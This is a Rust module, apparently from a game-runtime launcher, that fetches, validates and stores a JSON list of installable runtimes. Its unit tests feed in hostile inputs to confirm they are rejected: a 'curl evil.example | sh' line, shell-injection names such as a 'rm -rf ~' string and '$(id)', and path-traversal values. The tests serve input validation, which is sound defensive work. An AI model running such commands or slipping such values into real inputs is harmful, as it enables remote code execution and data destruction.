//! The list of runtimes the launcher can install.
//!
//! The list is data in this repository (`catalog/runtimes.json`), so a project
//! that moves or ends needs a merged change and no launcher release. A copy is
//! embedded in the build; a newer one is fetched when the list is shown.
//!
//! An entry can only choose among things this launcher already implements: a
//! [`Source`], which fixes how a project is read and how a download is
//! checked, and a [`Kind`], which fixes how the package is built and started.
//! The one address it can bring is the host name of the project's own forge,
//! which the user sees and has to trust before anything is installed. It
//! carries no script, command or digest, and nothing in it turns a check or
//! the safety warning off. Every text that reaches a file name, an address or the
//! generated launch script is restricted to harmless characters.
//!
//! The format is described in `docs/RUNTIME-LIST.md`.

use crate::gpu::{Card, GpuVendor};
use crate::runtime_build::{self, Pin, Recipe};
use crate::storage;
use crate::tools::Tools;
use serde::{Deserialize, Serialize};
use serde_json::Value;
use std::collections::BTreeSet;
use std::path::Path;
use std::sync::{Mutex, OnceLock};
use std::time::{Duration, Instant};

/// Where the newest list is read from. The only address this module contacts.
pub const ADDRESS: &str =
    "https://raw.githubusercontent.com/Benflex1/VI-Launcher/master/catalog/runtimes.json";
/// The stored copy, in the data directory. Disposable: without it the list
/// embedded in the build applies.
pub const DOCUMENT: &str = "runtime-list.json";
/// The format this launcher reads. A higher number means older launchers must
/// not use the list.
const SCHEMA: u64 = 1;
const MAX_BYTES: usize = 256 * 1024;
const MAX_ENTRIES: usize = 100;
/// The list is fetched at most this often, whatever the outcome was.
const INTERVAL: Duration = Duration::from_secs(3600);

/// Where a project publishes its releases.
#[derive(Clone, Copy, Debug, PartialEq, Eq, Deserialize, Serialize)]
#[serde(rename_all = "lowercase")]
pub enum Source {
    /// GitHub, which records a SHA-256 for every release file.
    GitHub,
    /// A Gitea or Forgejo forge, named by the entry's `host`. These record no
    /// SHA-256: the release must carry the project's own `SHA256SUMS.txt`
    /// naming the package.
    Gitea,
    /// Radicle, where a project's ID says who may sign its source. The
    /// launcher fetches and checks that source itself (`radicle.rs`), so an
    /// entry names no package.
    Radicle,
}

/// What is inside a package: which program and script it holds, how the
/// launcher starts it, how it is built and which files it lacks.
#[derive(Clone, Copy, Debug, PartialEq, Eq, Deserialize, Serialize)]
#[serde(rename_all = "kebab-case")]
pub enum Kind {
    /// larp release package with its own `linux/run.sh` (LarpCity).
    LarpLinux,
    /// VODKA portable package with `linux/run.sh`.
    Vodka,
    /// VIctory Bogdy's Windows package with its own `linux/play.sh`.
    VictoryBogdy,
    /// PengVIn, a Linux program that is built on this computer and installed
    /// where its own installer puts it (`pengvin_build.rs`).
    Pengvin,
}

/// Which file of a release is the package.
#[derive(Clone, Debug, PartialEq, Eq, Deserialize, Serialize)]
#[serde(untagged)]
pub enum Asset {
    Exact {
        name: String,
    },
    Pattern {
        prefix: String,
        suffix: String,
        /// Published in numbered parts (`<name>.001`, `<name>.002`, ...) whose
        /// joined name matches the pattern; the parts are downloaded in order
        /// and joined before the digest is checked.
        #[serde(default, skip_serializing_if = "is_false")]
        split: bool,
    },
}

/// No package, for a project that publishes source only. No file matches it.
impl Default for Asset {
    fn default() -> Self {
        Self::Exact {
            name: String::new(),
        }
    }
}

fn is_none(asset: &Asset) -> bool {
    *asset == Asset::default()
}

fn is_false(value: &bool) -> bool {
    !value
}

impl Asset {
    pub fn matches(&self, file: &str) -> bool {
        match self {
            Self::Exact { name } => file == name,
            Self::Pattern { prefix, suffix, .. } => {
                file.len() > prefix.len() + suffix.len()
                    && file.starts_with(prefix)
                    && file.ends_with(suffix)
            }
        }
    }

    pub fn split(&self) -> bool {
        matches!(self, Self::Pattern { split: true, .. })
    }

    /// For a split archive, the joined name and part number of `file`.
    pub fn part<'a>(&self, file: &'a str) -> Option<(&'a str, u32)> {
        if !self.split() {
            return None;
        }
        let (joined, number) = file.rsplit_once('.')?;
        if number.len() != 3 || !number.bytes().all(|byte| byte.is_ascii_digit()) {
            return None;
        }
        let number: u32 = number.parse().ok()?;
        (number > 0 && self.matches(joined)).then_some((joined, number))
    }

    /// A file name this pattern accepts.
    #[cfg(test)]
    pub fn sample(&self) -> String {
        match self {
            Self::Exact { name } => name.clone(),
            Self::Pattern { prefix, suffix, .. } => format!("{prefix}1.0.0{suffix}"),
        }
    }
}

/// The hardware a runtime needs. Empty means nothing is known to be missing.
#[derive(Clone, Debug, Default, PartialEq, Eq, Deserialize, Serialize)]
#[serde(default)]
pub struct Needs {
    /// Any one of these graphics cards: `amd`, `amd-rdna2` (that or newer),
    /// `nvidia`, `intel`.
    #[serde(skip_serializing_if = "Vec::is_empty")]
    pub gpu: Vec<String>,
    /// All of these processor features, such as `avx2`.
    #[serde(skip_serializing_if = "Vec::is_empty")]
    pub cpu: Vec<String>,
}

/// The names a list may use for graphics cards, in words.
const CARDS: [(&str, GpuVendor, &str); 4] = [
    ("amd", GpuVendor::Amd, "AMD"),
    ("amd-rdna2", GpuVendor::Amd, "AMD (Radeon RX 6000 or newer)"),
    ("nvidia", GpuVendor::Nvidia, "NVIDIA"),
    ("intel", GpuVendor::Intel, "Intel"),
];

impl Needs {
    fn is_empty(&self) -> bool {
        *self == Self::default()
    }

    /// Whether the graphics card will do. `None` when that cannot be told: the
    /// card is not recognised, or the list asks for something newer than this
    /// launcher.
    fn card_fits(&self, card: Option<Card>) -> Option<bool> {
        if self.gpu.is_empty() {
            return Some(true);
        }
        let card = card.filter(|card| card.vendor != GpuVendor::Other)?;
        let answers = self.gpu.iter().map(|need| {
            let (name, vendor, _) = CARDS.iter().find(|(name, ..)| need == name)?;
            if *vendor != card.vendor {
                Some(false)
            } else if *name == "amd-rdna2" {
                card.core.map(|core| core >= (10, 3))
            } else {
                Some(true)
            }
        });
        let answers: Vec<Option<bool>> = answers.collect();
        if answers.contains(&Some(true)) {
            Some(true)
        } else if answers.contains(&None) {
            None
        } else {
            Some(false)
        }
    }

    /// Whether this computer is known to have everything.
    pub fn met(&self, card: Option<Card>, has: impl Fn(&str) -> Option<bool>) -> bool {
        self.card_fits(card) == Some(true)
            && self.cpu.iter().all(|feature| has(feature) == Some(true))
    }

    /// What this computer lacks, in words. A need this launcher cannot check,
    /// and a graphics card it does not recognise, are not reported.
    pub fn unmet(&self, card: Option<Card>, has: impl Fn(&str) -> Option<bool>) -> Vec<String> {
        let mut unmet: Vec<String> = self
            .cpu
            .iter()
            .filter(|feature| has(feature) == Some(false))
            .map(|feature| format!("a processor with {}", feature.to_ascii_uppercase()))
            .collect();
        if self.card_fits(card) == Some(false) {
            let cards: Vec<&str> = CARDS
                .iter()
                .filter(|(name, ..)| self.gpu.iter().any(|need| need == name))
                .map(|(.., words)| *words)
                .collect();
            unmet.push(format!("an {} graphics card", cards.join(" or ")));
        }
        unmet
    }
}

/// The runtime to suggest for this computer among `entries`, and why in one
/// sentence: a native one when its needs are known to be met, otherwise the
/// first in the list. Nothing is suggested when none is known to fit.
pub fn recommended<'a>(
    entries: impl Iterator<Item = &'a Entry>,
    card: Option<Card>,
    has: impl Fn(&str) -> Option<bool>,
) -> Option<(&'a Entry, String)> {
    let fitting: Vec<&Entry> = entries
        .filter(|entry| entry.retired.is_none() && entry.needs.met(card, &has))
        .collect();
    if let Some(native) = fitting.iter().find(|entry| entry.kind == Kind::Pengvin) {
        let card = card.map_or("graphics", |card| card.vendor.label());
        return Some((
            native,
            format!("It runs directly on Linux, without Proton, and supports your {card} card."),
        ));
    }
    let first = fitting.first()?;
    let why =
        "It works with any graphics card. No native runtime is known to work on this computer.";
    Some((first, why.to_owned()))
}

/// Whether this processor has a feature, for the names a list may use.
pub fn cpu_has(feature: &str) -> Option<bool> {
    #[cfg(target_arch = "x86_64")]
    return match feature {
        "avx" => Some(std::arch::is_x86_feature_detected!("avx")),
        "avx2" => Some(std::arch::is_x86_feature_detected!("avx2")),
        "avx512f" => Some(std::arch::is_x86_feature_detected!("avx512f")),
        "bmi2" => Some(std::arch::is_x86_feature_detected!("bmi2")),
        "fma" => Some(std::arch::is_x86_feature_detected!("fma")),
        _ => None,
    };
    #[cfg(not(target_arch = "x86_64"))]
    None
}

/// One project in the list.
#[derive(Clone, Debug, PartialEq, Eq, Deserialize, Serialize)]
pub struct Entry {
    pub id: String,
    pub name: String,
    pub source: Source,
    /// The host name of the forge, for [`Source::Gitea`] only.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub host: Option<String>,
    /// `owner/name` on the source, or the project's ID on Radicle.
    pub repo: String,
    pub kind: Kind,
    /// `None` takes the newest non-prerelease release; a tag names a rolling
    /// release that is replaced in place upstream.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub tag: Option<String>,
    #[serde(rename = "package", default, skip_serializing_if = "is_none")]
    pub asset: Asset,
    /// It can be built from its source, for the kinds that have a recipe.
    #[serde(default, skip_serializing_if = "is_false")]
    pub buildable: bool,
    pub summary: String,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub note: Option<String>,
    #[serde(default, skip_serializing_if = "Needs::is_empty")]
    pub needs: Needs,
    /// Why it can no longer be installed, for a project that ended. An
    /// installed copy keeps working and stays listed until it is deleted.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub retired: Option<String>,
}

impl Entry {
    /// The project's page, which also tells one project from another.
    pub fn web(&self) -> String {
        match self.source {
            Source::GitHub => format!("https://github.com/{}", self.repo),
            Source::Gitea => format!("https://{}/{}", self.host_name(), self.repo),
            Source::Radicle => format!(
                "https://radicle.network/nodes/iris.radicle.network/rad:{}",
                self.repo
            ),
        }
    }

    /// Where the host describes the project itself, and below it its releases
    /// and tags.
    pub fn api(&self) -> String {
        match self.source {
            Source::GitHub => format!("https://api.github.com/repos/{}", self.repo),
            _ => format!("https://{}/api/v1/repos/{}", self.host_name(), self.repo),
        }
    }

    /// What messages call the host.
    pub fn host_name(&self) -> &str {
        match self.source {
            Source::GitHub => "GitHub",
            Source::Gitea => self.host.as_deref().unwrap_or_default(),
            Source::Radicle => "Radicle",
        }
    }

    /// How to build it from source, when it can be.
    pub fn build(&self) -> Option<&'static Recipe> {
        match self.kind {
            _ if !self.buildable => None,
            Kind::Vodka => Some(&runtime_build::VODKA),
            Kind::LarpLinux => Some(&runtime_build::LARPCITY),
            Kind::VictoryBogdy | Kind::Pengvin => None,
        }
    }

    /// Files its package lacks, fetched from their publishers and checked
    /// against pinned digests, for downloads and builds alike.
    pub fn extras(&self) -> &'static [Pin] {
        match self.kind {
            Kind::Vodka => runtime_build::VODKA_FSR,
            Kind::LarpLinux | Kind::VictoryBogdy | Kind::Pengvin => &[],
        }
    }

    fn check(&self) -> Result<(), String> {
        let wrong = |what: &str| Err(format!("the runtime {:?} has an unusable {what}", self.id));
        if !storage::id(&self.id) || !self.id.as_bytes()[0].is_ascii_alphanumeric() {
            return wrong("ID");
        }
        // The name is written into the generated launch script.
        if !self
            .name
            .starts_with(|first: char| first.is_ascii_alphanumeric())
            || self.name.len() > 40
            || !self
                .name
                .bytes()
                .all(|byte| byte.is_ascii_alphanumeric() || b" ._+-".contains(&byte))
        {
            return wrong("name");
        }
        if (self.source == Source::Radicle) != (self.kind == Kind::Pengvin) {
            return wrong("source");
        }
        if match &self.host {
            Some(host) => self.source != Source::Gitea || !public_host(host),
            None => self.source == Source::Gitea,
        } {
            return wrong("host");
        }
        let repo: Vec<&str> = self.repo.split('/').collect();
        if !match self.source {
            Source::Radicle => crate::radicle::is_project(&self.repo),
            _ => repo.len() == 2 && repo.iter().all(|part| safe_name(part)),
        } {
            return wrong("project");
        }
        if self.tag.as_deref().is_some_and(|tag| !safe_name(tag)) {
            return wrong("tag");
        }
        let package = match &self.asset {
            none if self.source == Source::Radicle => is_none(none),
            Asset::Exact { name } => safe_name(name),
            Asset::Pattern { prefix, suffix, .. } => safe_name(prefix) && safe_name(suffix),
        };
        if !package {
            return wrong("package name");
        }
        let texts = [
            Some(&self.summary),
            self.note.as_ref(),
            self.retired.as_ref(),
        ];
        if texts.into_iter().flatten().any(|text| {
            text.trim().is_empty() || text.len() > 600 || text.chars().any(char::is_control)
        }) {
            return wrong("description");
        }
        Ok(())
    }
}

/// Reads the entry an install recorded. One this launcher cannot use, written
/// by a newer launcher for example, counts as not recorded.
pub fn recorded<'de, D: serde::Deserializer<'de>>(value: D) -> Result<Option<Entry>, D::Error> {
    let value = Value::deserialize(value)?;
    Ok(serde_json::from_value::<Entry>(value)
        .ok()
        .filter(|entry| entry.check().is_ok() && entry.kind != Kind::Pengvin))
}

/// A plain host name such as `git.example.org`: lower-case, without a port, and
/// neither an address in numbers nor a name of the local network.
fn public_host(host: &str) -> bool {
    let labels: Vec<&str> = host.split('.').collect();
    let label = |label: &&str| {
        (1..=63).contains(&label.len())
            && !label.starts_with('-')
            && !label.ends_with('-')
            && label
                .bytes()
                .all(|byte| byte.is_ascii_lowercase() || byte.is_ascii_digit() || byte == b'-')
    };
    let last = labels.last().copied().unwrap_or_default();
    host.len() <= 253
        && labels.len() >= 2
        && labels.iter().all(label)
        && last.starts_with(|first: char| first.is_ascii_lowercase())
        && !["localhost", "local", "internal", "lan", "home"].contains(&last)
}

/// A tag, repository or file name that can be placed in a URL path and a file
/// name.
pub fn safe_name(name: &str) -> bool {
    !name.is_empty()
        && name.len() <= 128
        && name != "."
        && name != ".."
        && name
            .bytes()
            .all(|byte| byte.is_ascii_alphanumeric() || matches!(byte, b'.' | b'-' | b'_' | b'+'))
}

/// A checked list.
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct List {
    /// Rises with every change, so an older copy never replaces a newer one.
    pub revision: u64,
    pub entries: Vec<Entry>,
}

impl List {
    pub fn entry(&self, id: &str) -> Option<&Entry> {
        self.entries.iter().find(|entry| entry.id == id)
    }

    /// The entry to install, update or build; a retired one is refused.
    pub fn offered(&self, id: &str) -> Result<&Entry, String> {
        let entry = self
            .entry(id)
            .ok_or_else(|| format!("{id} is not a runtime VI Launcher can install"))?;
        match &entry.retired {
            Some(why) => Err(format!("{} is no longer available. {why}", entry.name)),
            None => Ok(entry),
        }
    }
}

/// Reads and checks a list. An entry of a kind or source this launcher does
/// not know is left out, so the list can name runtimes only newer launchers
/// can install. Any other mistake refuses the whole list.
pub fn parse(bytes: &[u8]) -> Result<List, String> {
    if bytes.len() > MAX_BYTES {
        return Err("the list is too large".into());
    }
    let value: Value =
        serde_json::from_slice(bytes).map_err(|error| format!("the list is not JSON: {error}"))?;
    from_value(&value)
}

fn from_value(value: &Value) -> Result<List, String> {
    match value["schema"].as_u64() {
        Some(SCHEMA) => {}
        Some(newer) if newer > SCHEMA => {
            return Err(format!("the list needs a newer launcher (format {newer})"));
        }
        _ => return Err("the list names no format".into()),
    }
    let revision = value["revision"]
        .as_u64()
        .ok_or("the list has no revision")?;
    let runtimes = value["runtimes"]
        .as_array()
        .filter(|runtimes| runtimes.len() <= MAX_ENTRIES)
        .ok_or("the list has no runtimes, or too many")?;
    let reviewed = crate::adapters::roster(false);
    let mut seen = BTreeSet::new();
    let mut entries = vec![];
    for runtime in runtimes {
        let unknown = |key: &str, known: fn(Value) -> bool| {
            runtime[key].is_string() && !known(runtime[key].clone())
        };
        if unknown("kind", |kind| serde_json::from_value::<Kind>(kind).is_ok())
            || unknown("source", |source| {
                serde_json::from_value::<Source>(source).is_ok()
            })
        {
            continue;
        }
        let entry: Entry = serde_json::from_value(runtime.clone())
            .map_err(|error| format!("a runtime in the list is incomplete: {error}"))?;
        entry.check()?;
        if !seen.insert(entry.id.clone()) || reviewed.iter().any(|known| known.id == entry.id) {
            return Err(format!("the ID {} is already taken", entry.id));
        }
        entries.push(entry);
    }
    Ok(List { revision, entries })
}

/// The list this build was made with.
pub fn built_in() -> &'static List {
    static LIST: OnceLock<List> = OnceLock::new();
    LIST.get_or_init(|| {
        parse(include_bytes!("../../catalog/runtimes.json")).expect("the embedded list is valid")
    })
}

#[derive(Deserialize, Serialize)]
struct Stored {
    checked: u64,
    list: Value,
}

fn stored(data: &Path) -> Option<(u64, List)> {
    let stored: Stored = storage::json(&data.join(DOCUMENT)).ok()?;
    Some((stored.checked, from_value(&stored.list).ok()?))
}

/// The newest list known, without the network.
pub fn current(data: &Path) -> List {
    match stored(data) {
        Some((_, list)) if list.revision > built_in().revision => list,
        _ => built_in().clone(),
    }
}

/// Keeps a fetched list, unless it is invalid or older than the one in use.
/// Returns whether the list in use changed.
fn store(data: &Path, bytes: &[u8], now: u64) -> Result<bool, String> {
    let fetched = parse(bytes)?;
    let known = current(data);
    if fetched.revision < known.revision {
        return Err(format!(
            "the list is older (revision {}) than the one in use ({})",
            fetched.revision, known.revision
        ));
    }
    let list = serde_json::from_slice(bytes).map_err(|error| error.to_string())?;
    storage::write_json(&data.join(DOCUMENT), &Stored { checked: now, list })
        .map_err(|error| error.to_string())?;
    Ok(current(data) != known)
}

/// Whether the last list was fetched long enough ago. A clock set back does
/// not stop updates.
fn due(data: &Path, now: u64) -> bool {
    stored(data).is_none_or(|(checked, _)| now.abs_diff(checked) >= INTERVAL.as_secs())
}

/// The last attempt of this launcher, so failures are not repeated either.
static ATTEMPT: Mutex<Option<Instant>> = Mutex::new(None);

/// Fetches the list when that is due, and returns whether it changed. A list
/// that cannot be fetched or used changes nothing: the known one stays.
pub fn refresh(tools: &Tools, data: &Path) -> bool {
    {
        let mut attempt = ATTEMPT
            .lock()
            .unwrap_or_else(|poisoned| poisoned.into_inner());
        if attempt.is_some_and(|at| at.elapsed() < INTERVAL) || !due(data, storage::now()) {
            return false;
        }
        *attempt = Some(Instant::now());
    }
    match fetch(tools).and_then(|bytes| store(data, &bytes, storage::now())) {
        Ok(changed) => changed,
        Err(error) => {
            eprintln!("The runtime list was not refreshed: {error}");
            false
        }
    }
}

fn fetch(tools: &Tools) -> Result<Vec<u8>, String> {
    let output = crate::runtime_install::curl(tools, "Reading the runtime list")?
        .args(["--max-time", "15", "--max-filesize"])
        .arg(MAX_BYTES.to_string())
        .arg(ADDRESS)
        .output()
        .map_err(|error| format!("the HTTPS client could not start: {error}"))?;
    if !output.status.success() {
        return Err(String::from_utf8_lossy(&output.stderr).trim().to_owned());
    }
    Ok(output.stdout)
}

/// An entry of the embedded list, for tests.
#[cfg(test)]
pub fn entry(id: &str) -> Result<&'static Entry, String> {
    built_in().entry(id).ok_or_else(|| format!("no {id}"))
}

#[cfg(test)]
mod tests {
    use super::*;
    use serde_json::json;

    const FILE: &[u8] = include_bytes!("../../catalog/runtimes.json");

    fn file() -> Value {
        serde_json::from_slice(FILE).unwrap()
    }

    fn bytes(value: &Value) -> Vec<u8> {
        serde_json::to_vec(value).unwrap()
    }

    /// The file with one change to its LarpCity entry.
    fn changed(change: impl FnOnce(&mut Value)) -> Result<List, String> {
        let mut list = file();
        change(&mut list["runtimes"][1]);
        parse(&bytes(&list))
    }

    /// Everything in the file is read: a misspelt or unknown key would be
    /// missing from what the entries write back.
    #[test]
    fn the_file_in_the_repository_is_valid_and_fully_understood() {
        let list = parse(FILE).unwrap();
        assert_eq!(
            json!({ "schema": SCHEMA, "revision": list.revision, "runtimes": list.entries }),
            file()
        );
        assert_eq!(built_in(), &list);
    }

    #[test]
    fn entries_name_projects_by_their_page() {
        let pages: Vec<String> = built_in().entries.iter().map(Entry::web).collect();
        assert_eq!(
            pages,
            [
                "https://github.com/skuza-oss/vodka",
                "https://git.larpcity.xyz/larpcity/larp",
                "https://git.victorybogdy.com/victory-bogdy/victory-bogdy",
                "https://radicle.network/nodes/iris.radicle.network/rad:z2K8fticzSEZb5PF9YDFk2GHY3V3b",
            ]
        );
        // An address, script or digest in an entry has no effect.
        let list = changed(|entry| {
            entry["url"] = "https://evil.example".into();
            entry["wrapper"] = "curl evil.example | sh".into();
            entry["verify"] = false.into();
        })
        .unwrap();
        assert_eq!(&list, built_in());
    }

    /// A project can move to another forge without a new launcher. The host
    /// stays a plain public name; the page built from it is what users trust.
    #[test]
    fn a_forge_is_named_by_a_plain_host_name() {
        let moved = changed(|entry| entry["host"] = "forge.new-home.example".into()).unwrap();
        let larp = moved.entry("larpcity").unwrap();
        assert_eq!(larp.web(), "https://forge.new-home.example/larpcity/larp");
        assert_eq!(
            larp.api(),
            "https://forge.new-home.example/api/v1/repos/larpcity/larp"
        );
        assert_eq!(larp.host_name(), "forge.new-home.example");
        for host in [
            "",
            "forge",
            "localhost",
            "git.localhost",
            "nas.local",
            "router.lan",
            "127.0.0.1",
            "0x7f.1",
            "[::1]",
            "git.example.org:8443",
            "git.example.org/x",
            "user@git.example.org",
            "Git.Example.org",
            "git..example.org",
            "git.example.org.",
            "-git.example.org",
            "git.exämple.org",
            "git.example.org\n",
        ] {
            assert!(
                changed(|entry| entry["host"] = host.into()).is_err(),
                "{host:?}"
            );
        }
        // Gitea needs a host, and only Gitea has one.
        assert!(changed(|entry| drop(entry.as_object_mut().unwrap().remove("host"))).is_err());
        assert!(changed(|entry| entry["source"] = "github".into()).is_err());
    }

    #[test]
    fn retired_entries_are_not_offered() {
        let list = built_in();
        let error = list.offered("vodka").unwrap_err();
        assert!(error.contains("no longer available"), "{error}");
        assert!(list.offered("larpcity").is_ok() && list.offered("victory-bogdy").is_ok());
        assert!(list.offered("unknown").is_err());
    }

    #[test]
    fn an_entry_only_a_newer_launcher_knows_is_left_out() {
        for (key, value) in [("kind", "future"), ("source", "elsewhere")] {
            let list = changed(|entry| entry[key] = value.into()).unwrap();
            let ids: Vec<&str> = list.entries.iter().map(|entry| entry.id.as_str()).collect();
            assert_eq!(ids, ["vodka", "victory-bogdy", "pengvin"], "{key}");
        }
    }

    /// PengVIn is source only: its entry has a Radicle ID and no package.
    #[test]
    fn only_a_radicle_project_comes_without_a_package() {
        let with = |key: &str, value: Value| {
            let mut list = file();
            list["runtimes"][3][key] = value;
            parse(&bytes(&list))
        };
        assert_eq!(entry("pengvin").unwrap().asset, Asset::default());
        assert!(!entry("pengvin").unwrap().asset.matches("pengvin.zip"));
        for (key, value) in [
            ("repo", json!("pengvin/pengvin")),
            ("repo", json!("z2K8ftic")),
            ("package", json!({ "name": "pengvin.zip" })),
            ("source", json!("github")),
            ("kind", json!("vodka")),
        ] {
            assert!(with(key, value.clone()).is_err(), "{key}: {value}");
        }
        let without = changed(|entry| {
            entry.as_object_mut().unwrap().remove("package");
        });
        assert!(without.is_err());
    }

    #[test]
    fn a_list_with_a_mistake_is_refused_as_a_whole() {
        let reviewed = crate::adapters::roster(false)[0].id.clone();
        let mistakes: Vec<(&str, Value)> = vec![
            ("id", json!("../escape")),
            ("id", json!("-flag")),
            ("id", json!("vodka")),
            ("id", json!(reviewed)),
            ("name", json!("Larp\"; rm -rf ~; \"")),
            ("name", json!("$(id)")),
            ("name", json!("Larp\nCity")),
            ("name", json!("")),
            ("repo", json!("larp")),
            ("repo", json!("../larp")),
            ("repo", json!("evil.example/x/y")),
            ("repo", json!("larpcity/larp?x=")),
            ("repo", json!("user@evil.example/larp")),
            ("tag", json!("v1/../../x")),
            ("package", json!({ "name": "" })),
            ("package", json!({ "name": "../larp.zip" })),
            ("package", json!({ "prefix": "", "suffix": "" })),
            ("package", json!("larp.zip")),
            ("summary", json!("")),
            ("summary", json!("x".repeat(601))),
            ("note", json!("bell \u{7}")),
            ("kind", json!(1)),
            ("source", json!(null)),
        ];
        for (key, value) in mistakes {
            let result = changed(|entry| entry[key] = value.clone());
            assert!(result.is_err(), "{key}: {value}");
        }
        for (key, value) in [
            ("schema", json!(2)),
            ("schema", json!(0)),
            ("schema", json!(null)),
            ("revision", json!(-1)),
            ("revision", json!("2")),
            ("runtimes", json!({})),
            ("runtimes", json!(vec![0; MAX_ENTRIES + 1])),
        ] {
            let mut list = file();
            list[key] = value.clone();
            assert!(parse(&bytes(&list)).is_err(), "{key}: {value}");
        }
        assert!(parse(b"<!doctype html><title>Sign in</title>").is_err());
        assert!(parse(&vec![b' '; MAX_BYTES + 1]).is_err());
    }

    #[test]
    fn needs_are_reported_only_when_they_are_known_to_be_unmet() {
        let needs = |gpu: &[&str]| Needs {
            gpu: gpu.iter().map(|name| (*name).to_owned()).collect(),
            cpu: vec!["avx2".into(), "future".into()],
        };
        let card = |vendor: GpuVendor| Some(Card::from(vendor));
        let has = |feature: &str| (feature == "avx2").then_some(false);
        assert_eq!(
            needs(&["amd", "intel"]).unmet(card(GpuVendor::Nvidia), has),
            ["a processor with AVX2", "an AMD or Intel graphics card"]
        );
        let has = |feature: &str| (feature == "avx2").then_some(true);
        for gpu in [card(GpuVendor::Amd), card(GpuVendor::Other), None] {
            assert!(
                needs(&["amd", "intel"]).unmet(gpu, has).is_empty(),
                "{gpu:?}"
            );
        }
        // Something only a newer launcher knows is neither missing nor met.
        assert!(
            needs(&["amd", "new"])
                .unmet(card(GpuVendor::Nvidia), has)
                .is_empty()
        );
        assert!(!needs(&[]).met(None, has));
        assert!(Needs::default().met(None, has));
        assert!(
            Needs::default()
                .unmet(card(GpuVendor::Nvidia), |_| Some(false))
                .is_empty()
        );
        assert_eq!(cpu_has("future"), None);
        assert_eq!(entry("victory-bogdy").unwrap().needs.cpu, ["avx2"]);
    }

    #[test]
    fn a_native_runtime_is_suggested_only_where_it_is_known_to_work() {
        let amd = |core| {
            Some(Card {
                vendor: GpuVendor::Amd,
                core,
            })
        };
        let suggested = |card, avx2| {
            let entries = built_in().entries.iter();
            recommended(entries, card, |_| Some(avx2)).map(|(entry, why)| (entry.id.as_str(), why))
        };
        for core in [(10, 3), (11, 0), (12, 0)] {
            let (id, why) = suggested(amd(Some(core)), true).unwrap();
            assert_eq!(id, "pengvin", "{core:?}");
            assert!(why.contains("supports your AMD card"), "{why}");
        }
        // RDNA 1, an older card or kernel, other makers, no card found.
        for card in [
            amd(Some((10, 1))),
            amd(None),
            Some(GpuVendor::Nvidia.into()),
            Some(GpuVendor::Intel.into()),
            None,
        ] {
            assert_eq!(suggested(card, true).unwrap().0, "larpcity", "{card:?}");
        }
        assert_eq!(suggested(amd(Some((11, 0))), false).unwrap().0, "larpcity");

        let pengvin = &entry("pengvin").unwrap().needs;
        let missing = |card| pengvin.unmet(card, |_| Some(true));
        assert_eq!(
            missing(amd(Some((10, 1)))),
            ["an AMD (Radeon RX 6000 or newer) graphics card"]
        );
        assert!(missing(amd(None)).is_empty(), "that is not known");
    }

    #[test]
    fn the_highest_revision_wins_and_a_bad_answer_changes_nothing() {
        let dir = tempfile::tempdir().unwrap();
        let data = dir.path();
        assert_eq!(&current(data), built_in());

        let version = |revision: u64, repo: &str| {
            let mut list = file();
            list["revision"] = revision.into();
            list["runtimes"][1]["repo"] = repo.into();
            bytes(&list)
        };
        let base = built_in().revision;
        // The published list is usually the embedded one.
        assert_eq!(store(data, FILE, 1000), Ok(false));
        assert_eq!(store(data, &version(base + 2, "new/larp"), 1000), Ok(true));
        assert_eq!(current(data).entry("larpcity").unwrap().repo, "new/larp");

        assert!(store(data, &version(base + 1, "old/larp"), 2000).is_err());
        assert!(store(data, b"<html>", 2000).is_err());
        assert_eq!(current(data).entry("larpcity").unwrap().repo, "new/larp");

        // A launcher built with the same or a newer list uses its own.
        storage::write_json(
            &data.join(DOCUMENT),
            &json!({ "checked": 1, "list": serde_json::from_slice::<Value>(&version(base, "stale/larp")).unwrap() }),
        )
        .unwrap();
        assert_eq!(&current(data), built_in());
        std::fs::write(data.join(DOCUMENT), b"{ nope").unwrap();
        assert_eq!(&current(data), built_in());
    }

    #[test]
    fn the_list_is_fetched_at_most_once_an_hour() {
        let dir = tempfile::tempdir().unwrap();
        assert!(due(dir.path(), 10_000));
        store(dir.path(), FILE, 10_000).unwrap();
        assert!(!due(dir.path(), 10_000 + 3599));
        assert!(due(dir.path(), 10_000 + 3600));
        assert!(due(dir.path(), 5_000), "the clock was set back");
    }
}
